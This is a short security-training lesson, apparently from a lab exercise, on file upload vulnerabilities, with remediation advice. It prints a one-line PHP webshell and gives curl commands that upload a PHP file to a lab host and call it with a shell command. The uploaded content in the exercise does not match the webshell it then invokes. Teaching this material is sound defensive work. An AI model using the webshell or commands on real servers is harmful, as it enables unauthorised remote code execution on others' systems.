# File Upload Vulnerabilities

## Concept: what can go wrong

File upload is one of the most dangerous features to build. A server that:

- trusts the client-provided filename and extension,
- stores the file inside the web root,
- and serves it back,

allows an attacker to upload **arbitrary content**, including code.

## Concept: the webshell

A webshell is a tiny script that runs whatever command you pass it:

    <?php echo shell_exec($_GET['cmd']); ?>

If a server executes `.php` files, uploading this turns the upload form into a remote terminal.

## Exercise

1. Upload a webshell:
   ```
   curl -X POST -d "filename=shell.php&content=<?php echo 'owned';?>" http://10.10.20.18/upload
   ```
2. Execute it:
   ```
   curl "http://10.10.20.18/uploads/shell.php?cmd=whoami"
   ```
   The response includes the flag.

## Remediation

- **Extension allowlist** (e.g. only png/jpg/pdf) + verify the file **content** (magic bytes).
- Store uploads **outside the web root**; serve via a handler that never executes scripts.
- Randomize file names; drop execute permissions.
- Scan uploads for malware and enforce size limits.

## Recap

- Unrestricted upload = the app becomes a code-execution primitive.
- Allowlist extensions, verify content, and serve uploads as inert files.
- Never store untrusted files in an executable location.
